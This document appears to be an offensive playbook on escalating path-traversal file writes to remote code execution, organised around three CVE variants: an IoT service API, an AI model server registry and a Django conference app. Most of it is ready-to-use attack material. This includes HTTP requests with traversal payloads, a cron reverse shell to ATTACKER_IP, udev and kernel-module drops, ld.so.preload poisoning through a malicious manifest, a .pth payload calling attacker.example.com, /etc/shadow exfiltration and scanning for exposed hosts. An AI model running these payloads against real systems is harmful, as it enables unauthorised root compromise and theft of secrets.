# File Write Path Traversal to RCE via OS/Runtime Auto-Load

**CVEs:** CVE-2024-31214, CVE-2024-24809 (GPS/IoT service API), CVE-2024-37032 (AI model server registry), CVE-2023-28458, CVE-2023-28459 (conference scheduling web app)

---

## Overview

Arbitrary file write via traversal → RCE when written to paths OS/runtime auto-loads on startup, hardware events, or process spawn. No code exec needed at write time; OS/interpreter triggers.

**Core pattern:**
1. ID file write endpoint deriving destination from attacker input without sanitization
2. `../` sequences (raw, URL-encoded, embedded in headers/fields) → escape upload dir
3. Write to OS/loader/runtime auto-execute target

---

## Indicators of Vulnerability

- Upload/file-serving endpoint with `os.path.join()`, string concat without normalization
- User values flow into path: filename, Content-Type, manifest digest, URL segment
- Service runs as root/SYSTEM
- No auth or guest/self-registration enabled by default

**Quick probe:** Send `../../../etc/passwd` (or URL-encoded) as filename/path. 200 or error revealing resolved path = traversal.

---

## Common Auto-Load RCE Targets

| Target Path | OS/Runtime | Trigger | Notes |
|---|---|---|---|
| `/etc/cron.d/<name>` | Linux (RHEL/CentOS) | Next cron cycle (≤1 min) | Filename can't contain `.` or `"` on Debian/Ubuntu |
| `/etc/udev/rules.d/<name>.rules` | Linux | Hardware event or reboot | Fires on any kernel `uevent` |
| `/etc/modules-load.d/<name>.conf` + `/etc/modprobe.d/<name>.conf` | Linux | Reboot | Requires pre-placed `.ko` payload |
| `/etc/ld.so.preload` | Linux (glibc) | Any new process spawn | Overrides shared lib load order for every process |
| `/usr/.../site-packages/<name>.pth` | Python | Worker restart / process spawn | One-liner `import` triggers `os.system()` |
| `C:\ProgramData\...\StartUp\<name>.lnk` | Windows | User login | LNK shortcut; generate with `pylnk` |

---

## Variant 1: GPS/IoT Service API — Content-Type Header Traversal to Crontab/udev/ld.so.preload

**CVEs:** CVE-2024-31214, CVE-2024-24809
**Affected:** GPS/IoT service API 5.1–5.12 (fixed in v6)

Device image upload API constructs path from three attacker-controllable inputs:
1. **Device `uniqueId`** — can contain `../`
2. **Static base filename** (`device`)
3. **File extension** — derived from `Content-Type` header

RFC 2231 parameter quoting lets extension embed full path:

```
Content-Type: image/png;a="/../../../../../etc/cron.d/backdoor"
```

Resolves to `/etc/cron.d/backdoor"`. Many parsers extract verbatim without stripping quote/validating path.

### Prerequisites

- Guest/self-registration enabled (default) — unauth upload
- Service as root — no permission restrictions

### Step 0: Fingerprint and Register

```http
GET /api/server HTTP/1.1
Host: target.example.com:8082
```

Vulnerable: `"registration": true` and `"version": "5.x"`.

```http
POST /api/devices HTTP/1.1
Host: target.example.com:8082
Content-Type: application/json

{"name": "test", "uniqueId": "../../../../../../tmp/probe"}
```

### RCE Method A: Crontab Drop (RHEL/CentOS — fires within 1 minute)

```http
POST /api/devices/1/image HTTP/1.1
Host: target.example.com:8082
Content-Type: image/png;a="/../../../../../etc/cron.d/revshell"

* * * * * root /bin/bash -c '/bin/bash -i >& /dev/tcp/ATTACKER_IP/ATTACKER_PORT 0>&1'
```

**Note:** Doesn't work on Debian/Ubuntu — crontab filenames can't contain periods or `"`.

### RCE Method B: udev Rule

```http
POST /api/devices/1/image HTTP/1.1
Host: target.example.com:8082
Content-Type: image/png;a="/../../../../../etc/udev/rules.d/99-pwn.rules"

KERNEL=="*",RUN+="/bin/bash -c 'touch /root/RCE'"
```

### RCE Method C: Kernel Module (fires on reboot)

1. Write compiled `.ko`:
   ```http
   Content-Type: image/png;a="/../../../../../root/a";a=b"
   Body: <compiled .ko file bytes>
   ```
2. Drop module load config:
   ```http
   Content-Type: image/png;a="/../../../../../etc/modules-load.d/a";a=b.conf"
   Body: a";a=b
   ```
3. Drop install directive:
   ```http
   Content-Type: image/png;a="/../../../../../etc/modprobe.d/a";a=b.conf"
   Body: install a";a=b /sbin/insmod '/root/a";a=b.ko'
   ```

### RCE Method D: Windows Startup LNK

```http
POST /api/devices/1/image HTTP/1.1
Host: target.example.com:8082
Content-Type: image/lnk

<LNK binary blob — generated with pylnk pointing to attacker payload>
```

```
"uniqueId": "../../../../../../ProgramData/Microsoft/Windows/Start Menu/Programs/StartUp/device"
```

### Filename Constraint Reference

| Technique | Resulting filename | Example |
|---|---|---|
| Extension from Content-Type | `device.<ext>` | `device.html` |
| RFC 2231 quoted param | `<prefix>"` | `revshell"` |
| RFC 2231 multi-param | `<p1>";a=<p2>` | `a";a=b` |

---

## Variant 2: AI Model Server Registry Manifest Traversal → ld.so.preload

**CVE:** CVE-2024-37032 ("Probllama")
**Affected:** AI model server <0.1.34

`/api/pull` downloads model layers from user registry. Manifest's `digest` constructs path:
```
/root/.ollama/models/blobs/<digest>
```
No validation → attacker registry returns manifest with `../` in `digest` → arbitrary writes.

### Step 1: Host Malicious Registry

```json
{
  "schemaVersion": 2,
  "mediaType": "application/vnd.docker.distribution.manifest.v2+json",
  "config": {
    "mediaType": "application/vnd.docker.container.image.v1+json",
    "digest": "../../../../../../../etc/ld.so.preload",
    "size": 15
  },
  "layers": [
    {
      "mediaType": "application/vnd.ollama.image.license",
      "digest": "../../../../../../../root/bad.so",
      "size": 7020
    }
  ]
}
```

### Step 2: Trigger Pull

```http
POST /api/pull HTTP/1.1
Host: target.example.com:11434
Content-Type: application/json

{"name": "attacker-registry.example.com/malicious-model"}
```

No auth by default.

### Step 3: ld.so.preload Poisoning → RCE

After pull: `/root/bad.so` = malicious shared lib; `/etc/ld.so.preload` contains `/root/bad.so`. Dynamic linker loads each lib in preload first — every new process loads `bad.so`. System-wide.

Trigger via any request spawning subprocess:

```http
POST /api/chat HTTP/1.1
Host: target.example.com:11434
Content-Type: application/json

{"model": "llama2", "messages": [{"role": "user", "content": "hello"}]}
```

### Bonus: Arbitrary File Read via Manifest Plant

1. Plant manifest at `/root/.ollama/models/manifests/<ATTACKER_IP>/library/manifest/latest` with path-traversal digest (`../../../../../../../etc/shadow`).
2. Trigger push:
   ```http
   POST /api/push HTTP/1.1
   Host: target.example.com:11434
   Content-Type: application/json

   {"name": "<ATTACKER_IP>/library/manifest"}
   ```
3. Server reads + transmits referenced file to attacker.

```bash
nmap -p 11434 --open <CIDR>
curl http://target.example.com:11434/api/tags
```

>1,000 exposed unauth instances on public internet.

---

## Variant 3: Web App Read+Write CVE Chain → Python.pth Site-Packages

**CVEs:** CVE-2023-28458 (read), CVE-2023-28459 (write)
**Stack:** Python/Django (conference scheduling)

Read first to find Python virtualenv, then write `.pth` to site-packages.

### CVE-2023-28458: Arbitrary File Read

```python
def serve_file(request, filename):
    file_path = os.path.join(MEDIA_ROOT, filename)  # no normalization
    return FileResponse(open(file_path, 'rb'))
```

```http
GET /media/../../etc/passwd HTTP/1.1
GET /media/%2e%2e%2f%2e%2e%2fetc%2fpasswd HTTP/1.1
GET /media/..%2F..%2Fetc%2Fpasswd HTTP/1.1
```

**High-value targets:**
```
../../etc/passwd
../../proc/self/environ          # VIRTUAL_ENV, PYTHONPATH, secrets
../../proc/self/cmdline
../../../etc/<app>/<app>.cfg
../../.env
```

### Step 1: Discover Python/Virtualenv via /proc/self/environ

```bash
curl "https://target.example.com/media/../../proc/self/environ" | tr '\0' '\n' | grep -i python
# VIRTUAL_ENV=/opt/pretalx/.venv
# PYTHONPATH=/opt/pretalx/.venv/lib/python3.9/site-packages
curl "https://target.example.com/media/../../proc/self/cmdline" | tr '\0' '\n'
```

### CVE-2023-28459: Arbitrary File Write

```python
def upload_file(request):
    uploaded_file = request.FILES['file']
    filename = uploaded_file.name  # UNTRUSTED
    dest_path = os.path.join(UPLOAD_DIR, filename)
    with open(dest_path, 'wb') as f:
        f.write(uploaded_file.read())
```

### Step 2: Write .pth to site-packages

Python processes every `.pth` in `site-packages` at startup. Lines beginning `import` execute.

```bash
PAYLOAD_PATH="../../../../../../opt/pretalx/.venv/lib/python3.9/site-packages/rce.pth"

curl -X POST "https://target.example.com/api/upload" \
  -H "Authorization: Token YOUR_TOKEN" \
  -F "file=@/dev/stdin;filename=$PAYLOAD_PATH;type=text/plain" <<< \
  "import os; os.system('curl https://attacker.example.com/rce?\$(id)')"
```

**Practical site-packages targets:**
```
/usr/local/lib/python3.X/dist-packages/evil.pth
/opt/<app>/.venv/lib/python3.X/site-packages/evil.pth
/home/<app>/.local/lib/python3.X/site-packages/evil.pth
```

### Step 3: Trigger Execution

Wait for Gunicorn/uWSGI worker restart, force via burst exhausting workers.

---

## Validation and Impact Demonstration

```bash
# Write to /tmp — always writable, no execution risk
curl -X POST "https://target.example.com/api/upload" \
  -F "file=@/dev/stdin;filename=../../../../../../tmp/traversal_confirmed.txt" <<< "probe"
curl "https://target.example.com/media/../../tmp/traversal_confirmed.txt"
```

OOB confirmation:
```bash
* * * * * root nslookup rce-confirmed.attacker-oob.example.com
import os; os.system("nslookup rce-confirmed.attacker-oob.example.com")
```

```
Attacker-controlled input → Path traversal → Arbitrary file write → OS/runtime auto-load path → Code execution as service user (root in default configs) → Full host compromise
```

All three variants **P1/Critical** (RCE typically as root).

---

## Key Takeaways

- **`Content-Type` header as traversal vector** (RFC 2231 quoting) frequently missed. Any header/field contributing to filename = traversal candidate.
- **Even constrained filename control sufficient for RCE** — cron.d, udev, modprobe, LNK tolerate unusual chars.
- **`ld.so.preload` poisoning = system-wide RCE** — single write → exec on every subsequent process spawn.
- **Python `.pth` files execute on interpreter startup** — virtualenv discovery via `/proc/self/environ` makes this reliable.
- **Registry/manifest trust = recurring class** — any tool pulling from user-specified registries + constructing paths from manifest fields without validation = vulnerable.
- **Default configurations compound impact** — unauth APIs, `0.0.0.0` binding, root execution common defaults.
- **Read + write CVE chains multiplicative** — read provides recon to make write reliable across deployments.
